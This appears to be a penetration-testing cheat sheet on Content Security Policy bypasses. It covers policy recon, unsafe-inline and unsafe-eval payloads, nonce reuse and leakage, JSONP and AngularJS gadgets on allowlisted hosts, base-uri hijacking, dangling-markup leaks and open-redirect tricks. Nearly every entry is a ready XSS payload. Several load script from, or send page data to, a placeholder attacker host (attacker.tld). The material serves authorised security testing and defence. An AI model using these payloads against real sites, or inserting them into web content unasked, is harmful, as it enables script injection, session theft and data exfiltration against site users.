---
title: "CSP Bypass Cheat Sheet: Nonces, Allowlists and Script Gadgets"
description: >-
  Content Security Policy testing references for unsafe directives, nonce weaknesses, allowlisted script gadgets, base URLs and dangling markup.
icon: ban
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# CSP Bypass

## CSP Bypass — Cheat Sheet

{% hint style="info" %}
**What is CSP Bypass?**

Content Security Policy restricts browser resource loading and certain script behaviors. A bypass requires an existing injection or script-loading capability plus a path that the effective policy permits; a permissive directive alone does not create injection.
{% endhint %}

<details open>

<summary>Recon &amp; Policy Analysis</summary>

{% code title="Also check the &lt;meta http-equiv=&quot;Content-Security-Policy&quot;&gt; tag in HTML, which can carry a separate policy." overflow="wrap" %}
```bash
curl -sI https://target.tld/ | grep -i 'content-security-policy'
```
{% endcode %}

{% code title="Google&#x27;s CSP Evaluator encodes a large list of CDN hosts that host JSONP or framework gadgets." overflow="wrap" %}
```text
https://csp-evaluator.withgoogle.com/  (or the Payload Playground CSP Evaluator tool)
```
{% endcode %}

{% code title="A common misconfiguration: shipping Report-Only to prod thinking it blocks injection." overflow="wrap" %}
```text
Content-Security-Policy-Report-Only: default-src 'self'; report-uri /csp
```
{% endcode %}

{% code title="object-src and base-uri must be set explicitly — they ignore default-src." overflow="wrap" %}
```text
default-src 'self'  (no script-src, no object-src, no base-uri)
```
{% endcode %}

</details>

<details open>

<summary>Weak Keywords: unsafe-inline / unsafe-eval / wildcards</summary>

{% code title="Policy: script-src &#x27;self&#x27; &#x27;unsafe-inline&#x27;" overflow="wrap" %}
```html
<script>alert(document.domain)</script>
```
{% endcode %}

{% code title="Works whenever inline scripts are allowed (no nonce-only enforcement)." overflow="wrap" %}
```html
<img src=x onerror=alert(document.domain)>
```
{% endcode %}

{% code title="Policy: script-src &#x27;nonce-...&#x27; &#x27;unsafe-eval&#x27; — eval gadgets bypass the nonce requirement." overflow="wrap" %}
```html
<script>eval(location.hash.slice(1))</script>  →  #alert(document.domain)
```
{% endcode %}

{% code title="Policy: script-src https: loads any HTTPS origin; script-src * loads anything." overflow="wrap" %}
```html
<script src=https://attacker.tld/x.js></script>
```
{% endcode %}

{% code title="Policy: script-src &#x27;self&#x27; data:" overflow="wrap" %}
```html
<script src=data:text/javascript,alert(document.domain)></script>
```
{% endcode %}

</details>

<details open>

<summary>Nonce &amp; Hash Weaknesses</summary>

{% code title="Test by requesting the page twice and comparing the nonce attribute." overflow="wrap" %}
```html
<script nonce="REUSED_NONCE">alert(document.domain)</script>
```
{% endcode %}

{% code title="Reflected/stored XSS where the page&#x27;s current nonce is visible in the markup." overflow="wrap" %}
```html
<script src="//attacker.tld/x.js" nonce="VALID_NONCE"></script>
```
{% endcode %}

{% code title="Combine with dangling-markup or CSS exfiltration to read the nonce char-by-char." overflow="wrap" %}
```html
<link rel=preload href=//attacker.tld nonce=VALID_NONCE> / nonce-leak via <script nonce=...> attribute exfil
```
{% endcode %}

{% code title="Hash-based CSP only protects exact content — a CDN gadget with a matching hash still runs." overflow="wrap" %}
```html
<script src="https://allowed-cdn.tld/known-lib.js?VALID_NONCE_OR_HASH"></script>
```
{% endcode %}

</details>

<details open>

<summary>Allowlisted-Host Gadgets: JSONP &amp; CDN Frameworks</summary>

{% code title="Works when *.google.com (or similar) is allowlisted. JSONPBypass / Google&#x27;s list documents many such endpoints." overflow="wrap" %}
```html
<script src="https://accounts.google.com/o/oauth2/revoke?callback=alert(document.domain)"></script>
```
{% endcode %}

{% code title="Enumerate JSONP endpoints on each allowlisted domain (?callback=, ?jsonp=, ?cb=)." overflow="wrap" %}
```html
<script src="https://www.youtube.com/oembed?callback=alert(1)&url=https://youtu.be/x"></script>
```
{% endcode %}

{% code title="Allowlisted host serves AngularJS (e.g. ajax.googleapis.com, cdnjs). ng-csp avoids unsafe-eval need." overflow="wrap" %}
```html
<div ng-app ng-csp><div ng-click=$event.view.alert(1337)>click</div></div>  +  <script src="//ALLOWED_CDN/angular.min.js"></script>
```
{% endcode %}

{% code title="AngularJS &lt; 1.6 had a removable sandbox; even later versions are exploitable as CSP gadgets." overflow="wrap" %}
```html
<input autofocus ng-focus="$event.path|orderBy:'[].constructor.from([1],alert)'">  (AngularJS sandbox-escape style)
```
{% endcode %}

{% code title="Use when the CDN host is trusted and you can inject AngularJS directives/interpolation." overflow="wrap" %}
```text
<x ng-app>{{constructor.constructor('alert(1)')()}}</x>
```
{% endcode %}

{% code title="Reference: Lekies/Kotowicz &#x27;Trusted Types &amp; script gadgets&#x27; research and the CSP bypass cheatsheets." overflow="wrap" %}
```html
<script src=//ALLOWED_CDN/prototype.js></script> <script src=//ALLOWED_CDN/angular.js></script> (script-gadget chaining)
```
{% endcode %}

</details>

<details open>

<summary>base-uri, Dangling Markup &amp; Injection Tricks</summary>

{% code title="Most effective when the page uses relative &lt;script src=&quot;app.js&quot;&gt; with a nonce — your base hijacks where it loads from." overflow="wrap" %}
```text
<base href="https://attacker.tld/">
```
{% endcode %}

{% code title="Useful when CSP blocks script execution but img/connect to your host (or a wildcard) is allowed." overflow="wrap" %}
```html
<img src='https://attacker.tld/log?leak=  (unclosed quote — dangling markup)
```
{% endcode %}

{% code title="Pick a sink whose destination scheme/host is permitted by the policy (or unconstrained)." overflow="wrap" %}
```html
<link rel=prefetch href="https://attacker.tld/?"  (or <meta http-equiv=refresh ...) dangling sink
```
{% endcode %}

{% code title="Look for upload dirs, user-content paths, or content-type confusion on the same origin." overflow="wrap" %}
```text
Content-Security-Policy: script-src 'self'  →  upload/host JS at https://target.tld/uploads/x.js then <script src=/uploads/x.js>
```
{% endcode %}

{% code title="Open redirects can also relax allowlisted-path restrictions to the host root." overflow="wrap" %}
```html
<script src="https://target.tld/redirect?url=https://attacker.tld/x.js"></script>
```
{% endcode %}

{% code title="CSP path matching is prefix-based; redirects and traversal can reach unintended files." overflow="wrap" %}
```html
<script src="https://allowed-cdn.tld/some/../../path/x.js">  /  ;%2f path tricks
```
{% endcode %}

</details>
